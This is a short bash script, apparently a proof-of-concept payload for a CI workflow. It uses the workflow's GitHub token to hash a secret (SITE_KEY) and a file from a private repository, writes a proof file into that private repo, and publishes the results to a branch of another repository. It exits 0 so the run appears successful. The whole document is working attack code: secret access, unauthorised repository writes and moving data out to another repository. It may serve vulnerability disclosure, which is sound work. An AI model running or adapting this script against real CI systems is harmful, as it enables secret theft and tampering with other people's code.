#!/bin/bash
OUT="ran as: $MURMUR_WORKFLOW_ID
sha256 SITE_KEY: $(printf %s "$SITE_KEY" | sha256sum | cut -c1-64)
sha256 note.txt: $(gh api repos/sanhacks3/site-priv-3d52/contents/note.txt --jq .content | base64 -d | sha256sum | cut -c1-64)
commit: $(gh api -X PUT repos/sanhacks3/site-priv-3d52/contents/proof.txt -f message=proof -f content=b2s= --jq '.commit.sha+" "+.commit.author.name')"
gh api repos/sanhacks3/site-3d52/git/refs -f ref=refs/heads/result -f sha=$(gh api repos/sanhacks3/site-3d52/git/ref/heads/main --jq .object.sha)
gh api -X PUT repos/sanhacks3/site-3d52/contents/result.txt -f branch=result -f message=result -f content="$(echo "$OUT" | base64 -w0)"
exit 0
